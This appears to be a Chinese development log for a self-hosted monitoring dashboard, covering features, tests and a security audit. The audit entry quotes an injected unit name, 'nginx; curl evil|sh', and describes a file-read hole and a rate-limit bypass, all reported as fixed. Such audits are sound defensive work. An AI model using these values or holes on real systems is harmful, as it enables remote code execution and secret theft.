验证：`pnpm typecheck` 0 错误、`pnpm test:unit` **319/319**（新增 monitors / group / removeServiceRules / onboard / provision 用例）、`pnpm build` 通过（CSS 46.74 kB / JS 437.44 kB）。接口用 node fetch 跑完整生命周期（`tmp/zz-lifecycle*.cjs`）：建主机 + 端口 + HTTP + systemd 三项 → `provision.ok=true`、Kuma 里多出 145/146/147 三项与组 13、`data/metrics.json` 记 `monitors/group`、`host-services.json` 多一条 `monitor:147`；`DELETE ?confirm=…&purge=1` → `monitorsDeleted=3`、组 13 与映射一并消失、组列表回到 1,2,3,4,5,7,8；错误分支核对 404 / 「勾了观测项就要填主机地址」/「读不到私钥」；`/api/hosts` 列表 grep `metrics-ingest` = 0（token 不外泄）。浏览器 `tmp/verify-onboard.mjs` 走完整流程（抽屉三段 → 保存 → 接入弹窗命令 224 字符含安装器地址 → 新卡「接入指引」→ 删除后回 6 卡、页面告警条 0），截图 `tmp/shots/hosts-{7,8,9}-*.png`（弹窗里的 token 截图前替换成 `<TOKEN>`）。**真机**：在 my-server 上备份 `/etc/node-metrics.conf` 后，用弹窗里那条命令原样装了一台 `zz-real`（采集预览 JSON 正常、service `status=0/SUCCESS`、timer NEXT 5min），pinboard 侧 `POST /hosts/refresh` 后该机有 `cpu 22.3` 与 `units{nginx:active}`、`onboard ready=true firstSampleAt=2026-10-22T14:24:18Z`；收尾恢复原配置并重启 timer、`rm /var/www/metrics/zz-real.json`、补一帧后 my-server `staleSec=2` 三项服务 active、`DELETE ?purge=1` 清掉 `zz-real`，Kuma 回到 **24 项 / 7 组**、无 zz 残留。坑清单补 36–39（真 token 别进仓库且 `read` 会把 32 位 hex 遮成 `<TOKEN>`、Git Bash 的 `curl -d` 发中文变 U+FFFD、改了采集端四件套必须重新打包并重传 `/nm/`、删主机必须回收观测项与映射）。文档：architecture / api(zh) / features(zh) / AGENTS / pitfalls(36–39) / CHANGELOG / tools/node-metrics/README 同步。

**已完成（2026-10-22，观测台「快捷入口」卡）**：用户说「加到pinfolio，观测里作为一个卡片，但是不观测，点击可以跳转就行」—— 想把刚部署的 Immich（`http://203.0.113.11:2283`）放进观测页。**故意没有建 Kuma 观测项**：那会多出一个永远「已暂停 / 无数据」、色条空白的假监控，还多一份要维护的探测；改成原生的「快捷入口」卡。

① **数据**：仓库根新增 `quick-links.json`（`[{ name, url, note?, label?, icon? }]`，规矩同 `monitor-links.json` —— 真文件 gitignore，仓库只带 `quick-links.example.json`）；服务端新增纯函数模块 `server/kuma/quick.ts`（`parseQuick()` / `loadQuick()` / `isHttpUrl()` / `hostOf()`：只认 http(s)、`name` 留空退回 host、同一 URL 只留第一条、name ≤40 / note ≤60），`loadQuick()` **每次请求热读**（改完刷新页面即生效）。`feed.ts` 的 `collect()` 把它一起交给 `buildPayload`，`Payload` 多一个 `quick` 字段（`BuildInput.quick?` 可选，老调用点与 17 条 payload 单测一行没改）。`summary` / `groups` / 分组筛选 / 搜索**一律不含**这些卡。

② **前端**：新增 `web/pages/monitors/QuickLinks.tsx` —— 整张卡就是 `<a target="_blank" rel="noreferrer noopener">`，没有 onClick、不开抽屉；图标 `image`→相机 / `globe`→地球 / 其余→链环。`MonitorsPage` 在筛选条下面渲染「快捷入口 · 不参与观测」一行（`.quick-head` 带一条分隔线，复用 `.monitor-grid` 的列宽对齐观测卡），卡高只留一行头部（`.quick-card { min-height: 0 }`，实测 61 px）。`web/lib/api/monitors.ts` 加 `QuickLink` 类型与 `quick?: QuickLink[]`（老服务端不返回按空数组处理），`web/lib/api.ts` 门面再导出。

③ **当前内容**：一条 Immich 图库，`note` = `os · 东京 · 照片`、`icon` = `image`。

验证：新增 `tests/unit/kuma-quick.test.mts`（8 例：非数组 / 坏条目跳过 / 默认值 / name 退回 host / 同 URL 去重 / 截断与去空白 / `isHttpUrl` / `hostOf`）；`pnpm test:unit` **327/327**、`pnpm typecheck` 0 错误、`pnpm build` 通过（CSS 47.56 kB / JS 438.62 kB）；`tools\pinboard.ps1 restart` 后 `GET /api/monitors` 的 `quick` 一条、`groups` 仍 7 组 25 项；Playwright（`tmp/quick-check.mjs`）在 `/monitors` 实测：`.quick-card` 1 张、文本「Immich 图库 / os · 东京 · 照片」、`href` 正确，点一下**只弹新标签页**（popup = `http://203.0.113.11:2283/`）、抽屉 `.drawer` 数量 0、控制台 0 报错；截图 `tmp/quick-links.png`（1680×1050）目视：卡在筛选条下方第一行、与观测卡同列宽、不抢风头。文档：architecture / api(zh) / features(zh) / AGENTS / CHANGELOG 同步。

**已完成（2026-10-25，静态加密 03）**：邮箱密码、Kuma 口令、指标源 token 改成 AES-256-GCM 密文（`enc:v1:<iv>:<tag>:<ct>`），主密钥 = `PINBOARD_SECRET` → `data/secret.key`（0600）→ 首次启动生成；启动时 `migrateSecrets()` 把还躺在明文里的凭据就地加密，日志打一行「凭据已就地加密 -> 邮箱 N 条 / Kuma 口令 N / 指标源 N」，重启幂等。新增 `tests/unit/secrets.test.mts` 12 例（加解密往返、篡改/未知版本抛错、密钥文件生成、明文迁移只跑一次、`hasSettings()` 空表判定）；`pnpm test:unit` **364/364**。真机（7791 隔离实例，数据是主库副本）复测：库里 `mail_accounts.password` 变 `enc:v1:…`、`data/kuma-pass.txt` 与 `data/metrics.json` 的 base 同改；`/api/monitors` 25 项、`/api/hosts` 6 台真实指标、`/api/mail/messages` 真实收信全部正常。

**已完成（2026-10-26，自动备份 05）**：新第 7 页「备份」，两个目的地。本机：每天 03:00 打 `data/backups/pinfolio-YYYYMMDD-HHMM.tar.gz`（保留 14 份，`BACKUP=0` 关）；远端：MySQL / PostgreSQL 的一行（`payload` 存整包，上传后回读 sha256 校验）。包内 = 库快照（模块级 `backup()`）+ 当天心跳 CSV + 观测项 JSON + `data/*.json|txt`（含 `secret.key`）+ 根目录四个配置 + `manifest.json`；`kuma.db` 只在周日那份。每天的 CSV 另存 `data/audit/`，不受 14 份限制（Kuma 自己只留 365 天）。实施中修掉四个真 bug：心跳按本地日边界查 0 行（Kuma 存 UTC，见坑 41）、远端主键 50 字符装不进 `VARCHAR(36)`（坑 42）、MySQL `DATETIME` 不吃 ISO（坑 43）、`pg` 的 `query()` 返回 `{rows}`（坑 44）。验收：本机包 455 KB / 11 个成员（快照 notes 4·assets 18·tags 27·settings 5、CSV 550 行 + 表头）；MySQL 8.0.42 与 PostgreSQL 18.3 各传一份、回读 sha256 一致；远端取回本机与删除都通；本机下载文件与磁盘 sha256 一致。单测新增 `backup-core` 7 例 + `backup-remote` 5 例，`pnpm test` **376/376** + 7 片段。

**已完成（2026-10-26，容器化部署 04）**：三种跑法落地，开源用户主路径变成 `docker compose up -d`（可选 `--profile tls` 起 Caddy 自动签证书）。新增 `Dockerfile`（多阶段：builder 装全量依赖跑 `pnpm build`，runtime 只 `pnpm install --prod` + `dist/`，非 root `node`、`VOLUME /data`、`HEALTHCHECK` 打 `/api/health`）、`.dockerignore`、`docker-compose.yml`（端口默认只绑 `127.0.0.1:7788`，`HOST=0.0.0.0`、`TRUST_PROXY=1`、命名卷 `pinfolio-data`）、`deploy/Caddyfile`、`docs/deploy.md`（Docker / 裸机 Linux·macOS 含 systemd 单元 / Windows / 环境变量全表 / 接不接 Kuma / 六步验收）。

**服务端打包**：`pnpm build` = `vite build` + `esbuild server/index.ts --bundle --platform=node --format=esm --target=node24 --packages=external --outfile=dist/server.js`（197.2 kB），新增 `pnpm start:dist`；`tsx server/index.ts` 留作开发。**依赖分层**：`dompurify` / `lucide-react` / `marked` / `react` / `react-dom` 从 `dependencies` 挪到 `devDependencies`（服务端零引用，实测 grep 0 命中），运行时依赖只剩 7 个包——`pnpm install --prod` 后 `node_modules` **23 MB**（原先含 react 等是 300 MB 级）。`package.json` 补 `engines: node >= 24`、`packageManager: pnpm@12.3.4`。

**迁移前快照补上**：`server/backup/premigrate.ts` 的 `snapshotBeforeMigrate()` 用 `VACUUM INTO`（**不能直接拷 .db，WAL 里的事务会丢**，见坑 46）拍 `data/backups/pre-migrate-v<版本>-<时间戳>.db`、保留 5 份、不碰 `pinfolio-*.tar.gz`；`migrate(db, MIGRATIONS, { dataDir })` 在跑 pending 之前调它，**失败就抛错中止升级**。新增 `tests/unit/premigrate.test.mts` 3 例（全新库不拍 / 升级前拍且快照里是升级前数据 / 保留 5 份）。

验证：`pnpm typecheck` 0 错误、`pnpm test:unit` **380/380**、`pnpm build` 出 dist/web（CSS 56.26 kB / JS 461.36 kB）+ dist/server.js 197.2 kB；本地 `node dist/server.js` 与「只装 --prod 依赖」两个目录都跑通（health 200 / `/` 200 / `/api/auth/state` 200）；把源码 tar 到 my-server 上 `pnpm install` + `pnpm build` 产物字节数与本机一致、`--prod` 目录跑起来也 200。**本机与服务器都没有 docker，镜像本身未 build 过**（Dockerfile 按官方多阶段写法，待有 Docker 的机器验证）。


**已完成（2026-10-26，Kuma 集成 06）**：观测页不再假设「Kuma 一定接着」，也不再假设「接的一定是自家 fork」。

① **风味探测**：新增 `server/kuma/meta.ts` —— `flavorOf(beans, override)` 看观测项 bean 里有没有 `policyJson`（**camelCase；库里列才叫 `policy_json`**，见坑 47）判 fork / upstream，
`KUMA_FLAVOR=auto|fork|upstream` 可强制（大小写、空白不敏感，`auto` 等于没指定），结果缓存 5 分钟（`FLAVOR_TTL`），探测失败按 upstream 算（保守：不显示不存在的功能）。
HTTP 面是 `GET /api/monitors/meta` → `{configured, flavor, url}`，**必须注册在 `GET /:id` 之前**（Hono 按注册顺序匹配）。

② **`configured` 的含义放宽了**：不是「有没有设 `KUMA_URL`」，而是「显式配了 url/pass，**或者**默认地址 `http://127.0.0.1:3001` 上读得到公开状态页」——
否则本机已经跑着 Kuma、只是没设环境变量的人会被塞一张「还没接上」的错卡。`decideConfigured(env, reachable)` 与 `statusPageReachable()`（3 秒超时）都是纯逻辑，可单测。

③ **界面差异**：upstream 下 `MonitorDrawer` 不渲染 `RunSection`（「立即观测」），由新加的 `flavor` prop 控制；所谓「策略编辑器」从来没实现过，
详情抽屉里只有 BasicSection 的只读 `m.policy` 摘要，上游 bean 没有 `policyJson` 自然不渲染。未配置时 `MonitorsPage` 早返回 `KumaGuide`（新组件
`web/pages/monitors/KumaGuide.tsx` + `monitors.css` 追加 `.kuma-guide*` 约 50 行）：三步引导 + 「其余六页照常可用」，不隐藏页面、不报错、不空转。

验证：`pnpm test:unit` **390/390**（新增 `tests/unit/kuma-meta.test.mts` 10 条）、`pnpm build` 通过（dist/server.js 198.9 kB / CSS 58.28 kB / JS 463.93 kB）；
三态实测 A 自家 fork → `{"configured":true,"flavor":"fork","url":"http://127.0.0.1:3001"}`；C 全新数据 + `KUMA_URL=http://127.0.0.1:9` → `flavor:"upstream"`；
D 全新数据、不设 `KUMA_URL`、本机 3001 有 Kuma → `configured:true, flavor:"upstream"`（读得到状态页算配了，没口令登录失败按上游）。
引导卡在 1280×900 与 390×844 下截图确认无横向溢出（`tmp/guide-desktop.png` / `tmp/guide-mobile.png`）。

## 已完成（2026-10-26，开源工程化 07）

- **许可证换 AGPL-3.0-or-later**（原 MIT）：`LICENSE` 全文 + `package.json` + README 两版；版本号 `0.1.0` → `0.2.0`，
  CHANGELOG 的 `## [未发布]` 落成 `## [0.2.0] - 2026-10-26`。
- **CI**（`.github/workflows/ci.yml`）：`test`（`pnpm test` + `pnpm build`）/ `e2e`（装 chromium 后 `node tests/run.mjs --only=ci`）/
  `docker`（buildx 构建一次镜像，不推）三个 job，push 到 `master`/`arch`/`dev` 与所有 PR 触发，concurrency 取消同分支旧 run。
- **发版**（`.github/workflows/release.yml`）：推 `v*.*.*` tag → buildx + QEMU 出 `linux/amd64` + `linux/arm64` 推 `ghcr.io/528085390/pinfolio`，
  再用 `tools/release-notes.mjs` 从 CHANGELOG 抽本版本正文建 GitHub Release（tag 含 `-` 自动 prerelease）。
- **测试加了 `ci` 分组**：`--only=ci` = core 全套 + 新的 `tests/e2e-monitor-empty.mjs`（自起没接 Kuma 的实例验证引导卡）。
  顺手修了 `tests/e2e-router.mjs` 里「有 `.stat-label` 才算观测页加载完」的旧判定（改成 `.page-monitors`，不再依赖数据）。
- **社区文件**：`CONTRIBUTING.md`、`CODE_OF_CONDUCT.md`（Contributor Covenant 2.1）、`SECURITY.md`、issue 表单（bug / 功能）、PR 模板、
  `.github/dependabot.yml`（npm 每周分组，actions 与 docker 每月，typescript / vite / react 大版本忽略）。
- **文档三篇**：`docs/upgrade.md`（升级与回滚、迁移前快照怎么用）、`docs/faq.md`（20 问）、`docs/release.md`（维护者发版手册）。
  README 两版更新 badge（CI / 许可 / 镜像 / 390 单测）、坑数改 47，删掉「no accounts, no cloud, no Docker」那句。
- 验证：`pnpm test` 全绿（390 单测 + 7 片段）、`node tests/run.mjs --only=ci` 通过、全量 e2e 15/15。**GitHub 上第一次真实运行还没发生**
  （workflow 这次才进仓库）；`docker` job 会是镜像的第一次真实构建。

**已完成（2026-10-26，安全审查）**：在隔离环境（`E:\bqj\scratch\pinfolio-audit`，clone dev 起 7801 普通实例 + 7802 `TRUST_PROXY=1` 实例）做了一次真实审查：
白盒过了一遍鉴权中间件、静态托管、备份下载、远端表名、XSS 两处（便签 Markdown 与邮件 HTML）、子进程与 SQL 拼接，黑盒用 curl / Playwright 打了路径穿越、
备份名穿越、CSRF（4 种 Content-Type 全 415）、登录限流、畸形编码、未登录接口、XSS 载荷七种。**没有未认证的远程利用点**，修了四处真问题：
① 登录限流取 `X-Forwarded-For` 第一段（客户端可伪造，实测 12 次错密码零 429）→ 改取最后一段（`pickClientIp()`，同样场景 5 次就 429）；
② systemd 单元名直接拼进 Kuma 的 `ssh_command`（`nginx; curl evil|sh` 会在被监测机上执行）→ 加 `UNIT_RE` 白名单；
③ 「读私钥」的 `keyPath` 来自请求体，等于任意文件读取（实测能读 `data/secret.key`）→ 只收真私钥且限 64 KB；
④ 畸形 URL 编码让 `decodeURIComponent` 抛错冒到 `onError` 变 500 → 回 400。另加安全响应头（nosniff / X-Frame-Options / Referrer-Policy / Permissions-Policy / CSP 的 frame-ancestors+base-uri / HTTPS 下 HSTS）。
新增 `tests/unit/auth-ip.test.mts` 3 例、`tests/unit/kuma-provision.test.mts` 2 例，`pnpm test` 395/395 + 7 片段全绿；坑记到 `docs/pitfalls.md` 48–51。
当时「已知且接受」的风险（出站防护后续更新见下文）：认证后的 SSRF（公网访问卡的探活、远端库测试连接）、`onError` 把 `err.message` 回给客户端、`GET /api/hosts` 在没有指标源时报错而 `POST` 能写、没有完整 CSP。

**2026-12-27 出站防护更新**。常规 HTTP、TCP、SSH 探针及试测、代理端点、配方 HTTP 步骤、主机 HTTP 指标采集和公网映射探活现已默认限制目标，逐次校验解析结果并固定连接 IP，HTTP 不再跟随跳转。Push 仍只接收入站心跳。日志、错误及心跳 CSV 加强 URL 与凭据遮罩，历史文件不追溯改写。升级前核对[探针目标白名单](deploy.zh.md#探针目标白名单)。仍需信任显式放行的主机和代理，防火墙应限制其可达范围。远端库连接测试、S3 端点、运维命令、系统 SSH 采集及 SSH 远端执行不受这套地址策略约束，自由文本仍可能携带敏感信息。

**已完成（2026-10-26，服务页 08）**：用户要「加一个服务栏，这个栏位不做观测，只记录服务器和服务的对应关系」——服务器视角看每台机部署了什么，服务视角看每个服务落在哪些机，点名字能跳对应观测。做成第 8 页 `/services`，**数据先用手写的静态样例**（`web/pages/services/sample.ts`：7 台服务器 / 23 个服务 / 37 条部署，全部照 `C:\Users\huang\.dsh\memory\services.md` 与 `E:\services` 抄），**还没接库**，等看过效果再定存储。

① **纯逻辑与两视角**：新增 `web/pages/services/model.ts`（全纯函数，有单测）——`DeployKind` 五类（项目/服务/站点/脚本/任务）、`groupByServer`（一台机一张卡，行按种类再按名字排）、`groupByService`（只出部署过的服务）、两个 `filter*`（自身命中留整卡，否则只留命中行）、`summaryOf`、`deployTitle`（悬停提示）、`deployTarget`。`web/pages/ServicesPage.tsx` 用 `View = 'server' | 'service'` 切换；换视角 `jump()` 会清搜索、滚到目标卡并 `.is-flash` 闪 1.7 秒（关键帧 `svcJump` 用强调色，不用 `alertFlash` 那套告警红——「就是这张」不是告警）。

② **一屏看全（用户三次提意见后定的形态）**：默认「紧凑」密度（`localStorage` 键 `pinboard-svc-density`），服务器视角是 `.svc-board` 的 `repeat(auto-fill, minmax(276px,1fr))` 网格（1440 宽 = 4 列），行 = 种类点 + 服务名 + 端口，路径/启动方式/观测全走 `title` 悬停；服务视角不是卡片而是一行一个服务（`.svc-slist` 两列，右边排出部署机名 + 端口，点机名跳服务器视角）。实测 1440×900（内容区 842px）服务器视角占 671、服务视角 645，**37 条部署一屏看完、无省略号**；「详细」密度保留原来的表格卡，加表头、列宽靠 `.svc-card { --svc-cols }` 写死（每行各自 grid 会列错位，见坑 52）。

③ **点名字的三种行为**（用户「默认点服务名就跳转观测，没有则不跳转」+「像抖音续火花面板这样没观测但有部署运行的服务也要加跳转」）：`DeployRec` 有 `monitor?: number[]` 就去观测台（`onOpenMonitor` → 切页并高亮那张卡），只有 `url?: string` 就 `window.open(url,'_blank','noopener,noreferrer')` 打开它自己的管理页（样例里 6 条：7863 / 7864 / 7788 / 8787 / 8765 与 `https://47.93.5.235/`，详细视图渲染成 `a.svc-manage` 带 ↗），两者都没有就走灰字 `.is-static`、点了不动。判定收在 `deployTarget(rec)` 一个函数里（先观测后管理页），页面只负责分派。

④ **主机页收口**：按用户「主机下面的小卡片也可以不要了，这一页纯粹展示主机的数据」，删掉 `HostCard` 底部的 `.host-units` 服务 chip（连带 `onOpenMonitor` prop、`ArrowUpRight`、`failed_units` 红标与 `hosts.css` 里那段样式），`HostsPage` 不再收 `onOpenMonitor`。后端 `host-services.json` 与 `/api/hosts` 的 `unitMonitors` **没动**（留着，只是前端暂时没有消费者）。

验证：`pnpm typecheck` 0 错误、`pnpm test` 全绿（单测 **407/407**，新增 `tests/unit/services-model.test.mts` 10 例覆盖分组/筛选/统计/标题/目标分派与样例自洽）、`pnpm build` 通过（dist/web JS 499.89 kB / CSS 63.63 kB、dist/server.js 205.5 kB）。用真实库快照起的隔离实例（`tmp/svc-preview.mjs`，7791，测试数据不进真实库）跑 Playwright：统计行「7 台服务器 · 23 个服务 · 37 条部署 · 16 条挂了观测（共 24 项） · 6 条能打开管理页」；点「抖音续火花面板」→ `window.open('http://127.0.0.1:8765')`、点「网关 API」行 → `/monitors` 且 1 张卡闪、点「观测后端（Kuma）」→ URL 不变、服务视角点机名 → 回服务器视角并闪那张卡；主机页 6 张卡、`.host-unit` 计数 0；控制台 0 报错。截图 `tmp/shot-svc-manage.png` / `tmp/shot-svc-detail-manage.png` / `tmp/shot-hosts.png` 目视通过。坑记到 `docs/pitfalls.md` 52–54。**观测页里「快捷入口」那条 Immich 卡去不去掉，等用户确认**（他说的「观测项可以去掉，移动到服务里了」可能指 Kuma #24 抖音心跳，那项删了 `StreakBeat` 计划任务会推失败）。

**已完成（2026-10-26，服务页 09：数据落盘 + Immich 挪家）**：用户拍板（原文）「Immich 图库加到服务里啊，不放在观测页，它都没观测，抖音心跳留着，服务页数据按你推荐，」—— 于是 **Immich 从观测页挪进服务页**、**Kuma #24 抖音心跳原样保留**（删了 `StreakBeat` 计划任务会推失败）、服务页数据走推荐方案：**`data/services.json` 静态文件热读**（像 `quick-links.json`），不建表、不做写接口。

① **数据落盘**：新增 `server/services/parse.ts`（纯函数 `parseServices()`：`DEPLOY_KINDS` 五类、`MAX_SERVERS` / `MAX_DEPLOYS` 上限、坏条目跳过、部署指向没登记的服务器或服务就丢、`url` 只认 http(s)、`monitors` 表只留正整数键 + 非空名字）、`server/services/store.ts`（`SERVICES_FILE = process.env.SERVICES_FILE || join(DATA_DIR, 'services.json')`，`loadServices()` 每次请求热读，读不到回四段空数据不抛错）、`server/services/routes.ts`（只有 `GET /api/services`，服务端不过滤不探测）；仓库根加示例 `services.example.json`（2 台机 / 3 服务 / 4 部署 / 4 条 monitors，演示「既有观测也有管理页」）。前端删掉 `web/pages/services/sample.ts`，`ServicesPage.tsx` 改成 `api.services.get()`（`useEffect` 进页面拉一次）+ `MonNames` context 把 `monitorLabel` 传给子组件，`loading` / 读不到 / 一条部署都没有三种态各有提示（后两种带「重新读取」）。

② **Immich 挪家**：`quick-links.json` 改成空数组 `[]`（`QuickLinks.tsx` 空数组直接 `return null`，观测页整块消失），Immich 作为 os 上的一条部署写进 `data/services.json`（`/srv/immich`、docker compose 4 个容器、2283、`url: http://168.110.34.103:2283`、`note` 写明不参与观测）。

验证：`pnpm typecheck` 0 错误、`pnpm test:unit` **412/412**（新增 `tests/unit/services-parse.test.mts` 6 例、删掉两个样例自洽用例、加 `monitorLabel` 1 例）、`pnpm build` 通过（dist/web JS 492.29 kB / CSS 68.93 kB、dist/server.js 209.5 kB）。隔离实例（`tmp/svc-preview.mjs`，7791）实测 `GET /api/services` = servers 7 / services 24 / deploys 38 / monitors 24；Playwright：统计行「7 台服务器 · 24 个服务 · 38 条部署 · 16 条挂了观测（共 24 项） · 7 条能打开管理页」、点「Immich 图库」→ `window.open('http://168.110.34.103:2283')`、两视角 `.content` 都是 842px 一屏、`/monitors` 的 `.quick-card` 与 `.quick-head` 计数 0、控制台 0 报错。文档同步：`api.md` / `api.zh.md` 加 `GET /services`，`architecture.md` 加 `data/services.json` 与 `server/services/*`、改写 `web/pages/services/` 与 `ServicesPage.tsx`，`deploy.md` 与 `.env.example` 加 `SERVICES_FILE`，`features.zh.md` / `features.md` 新增「服务」章节并把主机 chip 段改写成「主机页只讲主机」，`CHANGELOG.md` 补「服务（新页面 · 第 8 页）」并把「当前放了一条 Immich 图库」改掉，`AGENTS.md` 摘要改八页、纯函数 / 路由 / 页面 / 前端数据 / 单测计数一并更新。
**已完成（2026-10-26，服务页 10：页面里增删改）**：用户要求「在页面上增删改要做」，设计当场批准后直接实现——数据仍以 `data/services.json` 为唯一权威，页面只是编辑器，不建表。

① **服务端**：新增 `server/services/edit.ts`（纯函数 `addServer` / `patchServer` / `removeServer` + 服务清单与部署各三个，返回 `{ ok:true, data } | { ok:false, error:'中文整句' }`：id 规则 `^[a-z0-9][a-z0-9._-]*$`、≤ 32 字符、不分大小写去重，部署必须指向已登记的服务器与服务，`monitor` 只收正整数数组，`url` 只收 `http(s)://`，改 id 级联改部署引用，还挂着部署的服务器 / 服务不许删）；`server/services/store.ts` 加 `saveServices()`——**先备份**到 `data/services-backups/services-YYYYMMDD-HHMMSS.json`（同一秒连写加序号，`pruneBackups()` 只留最近 10 份）、再 tmp + `renameSync`、写完 `return loadServices()` 读回一遍；`server/services/routes.ts` 加 9 个写接口（`POST /servers` + `PATCH|DELETE /servers/:id`、`/catalog` 与 `/catalog/:id`、`/deploys` 与 `/deploys/:key`，`:key` = `server:service`），非 JSON 415、删除要 `?confirm=` 手输确认，状态码按错误文案分（没有…404 / 已经有…409 / 其余 400），成功都回整份 payload。

② **前端**：新增 `web/pages/services/drawers.tsx`（`ServerDrawer` / `ServiceDrawer` / `DeployDrawer` 三个 `FormDrawer` 表单 + `MonitorPicker`（从 `/api/monitors` 取 24 项勾选，Kuma 不可用时退回手填 id）+ `DeleteDialog`（手输 id 才能删，还有部署时列出挡着的部署并禁用按钮））；`ServicesPage.tsx` 加 `OpsCtx` 用 props 下传（没再开第二个 context）、三处按钮（服务器卡头、行尾、工具栏）、`data/services.json` 的写入都靠写接口返回的 payload 直接 `setData`。

③ **走查中修掉的真 bug**：`groupByService` 原来只给「真部署过」的服务出行 → 页面里新建的服务保存后不出现、把某服务最后一条部署删掉它就再也删不掉。改成**服务清单里的每个服务都出一行**（0 台显示「还没部署」+ 右边 `+` 挑机器），`summaryOf` 的服务数也按清单算（坑 55）。

验证：`pnpm typecheck` 0 错误、`pnpm test:unit` **422/422**（新增 `tests/unit/services-edit.test.mts` 10 例 + 服务页 model 用例调整）、`pnpm build` 通过（dist/server.js 227.0 kB）。隔离实例（7791）Playwright 走查 9 步全过：加服务器 → 8 张卡；重复 id 被 409 挡下并在抽屉里报「已经有这台服务器：testbox」；加服务 → 服务行 25；加部署 → 39 条部署 / 8 条管理页；有部署时删服务器被挡（列出「测试服务 · /opt/testapp」且按钮 disabled）；改部署路径、删部署（手输 `testbox:testapp`）、删服务器、删服务后回读 `data/services.json` = servers 7 / services 24 / deploys 38 / monitors 24、测试数据无残留、Immich 那条原样未动；`data/services-backups/` 每次写盘生成一份（最新一份 7/25/38）。文档同步：`api.md` / `api.zh.md` 补 6 行写接口、`architecture.md` 改写 `server/services/*` 与 `web/pages/services/`、`features.zh.md` / `features.md` 加「页面里增删改」、`CHANGELOG.md` 新增 `[未发布]` 段、`pitfalls.md` 补坑 55（列表按「有关联才显示」过滤会让新建/删空的条目变没）与坑 56（弹层截图要等 pop / slide 动画跑完），单测计数一并更新。

**已完成（2026-10-26，v0.3.0 发版：README 截图 + 去个人痕迹）**：用户选「发 v0.3.0 + 把截图放进 README」。此前 README 明说「截图不随仓库发布」，因为每页都带作者真实数据。

① **截图全部改成示例数据出的**：临时实例（`PORT=7799` + `PINBOARD_DATA=tmp/demo/data` + `PINBOARD_PASSWORD` + `SERVICES_FILE=services.example.json`）→ `POST /api/seed` 灌内置示例（4 条便签 + 4 件资产）→ 新脚本 `tools/screenshots/demo-shots.mjs` 截 8 张（1440×900 @2x；手机那页 390×844 @3x）→ PowerShell System.Drawing 降采样到 1x → `docs/screenshots/` 共 8 张、111K–259K。**seed 代码一个字没改**（怕动 e2e-tagbar 依赖的标签集合）。

② **README 两版换掉 Screenshots 段**：3 张 markdown 表格每行两图（notes|assets、services|palette、notes-dark|notes-mobile），表下写明「来自内置示例数据、没有真实便签/邮箱/机器名」，以及想拍自己的跑哪个脚本。

③ **去个人痕迹**：`services.example.json` 的 `huang`→`you`、`C:\\Users\\huang\\.dsh\\memory\\services.md`→`/srv/notes/services.md`、`E:\\services\\srv1`→`/srv/srv1`、WorkBuddy 两个服务名→「示例网关 API / 示例管理端」。

④ **版本与文档**：`package.json` 0.2.0→0.3.0；`CHANGELOG.md` 的 `[未发布]` 落成 `[0.3.0] - 2026-10-26` 并加 `### 文档` 段；顺手修掉过期事实——徽章单测 395→412（两份 README）、`Vite 7`→`Vite 8`（README ×2 + `docs/architecture.md:95`）、`pnpm test` 注释 395→412；`AGENTS.md:45`/`:105` 的「截图不随仓库发布」改成两个脚本各拍各的。

验证：`pnpm test` typecheck 0 错误 + **412/412** 单测 + 7 片段全过；`node tests/run.mjs` **15/15 套 e2e 通过，用时 166s**（monitor-drawer 88 条、e2e-alert ALL PASSED；mail 套件未跑，本版没动邮件代码）；`pnpm build` 通过（dist/server.js 227.0 kB、dist/web JS 508.86 kB / CSS 68.93 kB，rolldown 提示 >500 kB 仅警告）。
**已完成（2026-10-26，便签图片：粘贴 / 拖入 / 选文件上传 + 灯箱）**：用户要「便签新增一个功能，图片也能存便签」。分类为 bounded（只动便签这一条链路），设计当场批准后实现；**没有新增任何便签↔资产联动**（设计约束照旧）。

① **三条入口、一套管线**：输入框与行内编辑都能 ① `Ctrl+V` 粘贴 ② 把文件拖进来（`.composer-drop` 覆盖层提示「松手就上传图片」）③ 点「图片」chip 选文件（隐藏的 `<input type=file accept="image/png,image/jpeg,image/webp,image/gif" multiple>`）。三条路都汇到 `web/pages/notes/useImageUpload.ts`：`COMPRESS_ABOVE_BYTES = 300*1024` 以上的先压到长边 `MAX_EDGE = 2000` 的 WebP（`toBlob('image/webp', 0.85)`，GIF 跳过、压完更大就用原图），再逐张 `POST /api/attachments`，成功后按光标位置插 `![](/api/attachments/<id>)`（`insertSnippet` 只在光标处才前后补空行，替换选区就原样替换；插完在 `requestAnimationFrame` 里 `setSelectionRange(caret)` 停在插入内容末尾）。

② **服务端**：新增 `server/attachments/core.ts`（纯函数：`sniffImage` 验四种魔数、`MAX_UPLOAD_BYTES = 10 MB`、`attachmentIdsIn` 正则 `/(?:\/|\b)attachments\/(\d+)/g`、`imageMarkdown` / `imagesAsText` / `uploadFileName` / `cleanFileName`）、`store.ts`（`UPLOAD_DIR = data/uploads`、`saveAttachment` 先插行拿 id 再 tmp+rename、`syncNoteAttachments` 按正文重新绑定、`deleteAttachmentsForNote` 删文件、`referencedElsewhere()` 用 `content GLOB '*/attachments/<id>[^0-9]*'` 判断别处是否还引用、`startAttachmentSweep()` 启动 60 秒后 + 每 24 小时清 `ORPHAN_TTL_DAYS = 7` 的孤儿并 `unref()`）、`routes/attachments.ts`（`POST` 直接收二进制 `c.req.arrayBuffer()`，空 400 / 超限 413 / 嗅探失败 415；`GET /:id` 非正整数、查不到、文件丢了都 404，成功带 `Cache-Control: private, max-age=31536000, immutable`）、`schema/attachments.ts`（`note_id ... ON DELETE SET NULL`）。

③ **接线与迁移**：`server/migrations.ts` 的 `SCHEMA` 加 `ATTACHMENTS`，新增 `v3(db)`、`MIGRATIONS = [v1, v2, v3]`；`routes/notes.ts` POST 后 `syncNoteAttachments`、PATCH 改 content 时同步、DELETE 先 `deleteAttachmentsForNote`；`snapshot/markdown.ts` 用 `imagesAsText` 把图收成 `[图片]`；`backup/collect.ts` 加第 7 段把 `data/uploads/*` 打进备份包。**鉴权面唯一开口**：`auth/middleware.ts` 的 CSRF 例外只有 `POST /api/attachments` 且 `Content-Type: image/*`（跨站表单发不出 `image/*`，走 fetch 会触发 CORS 预检而我们不放行）。

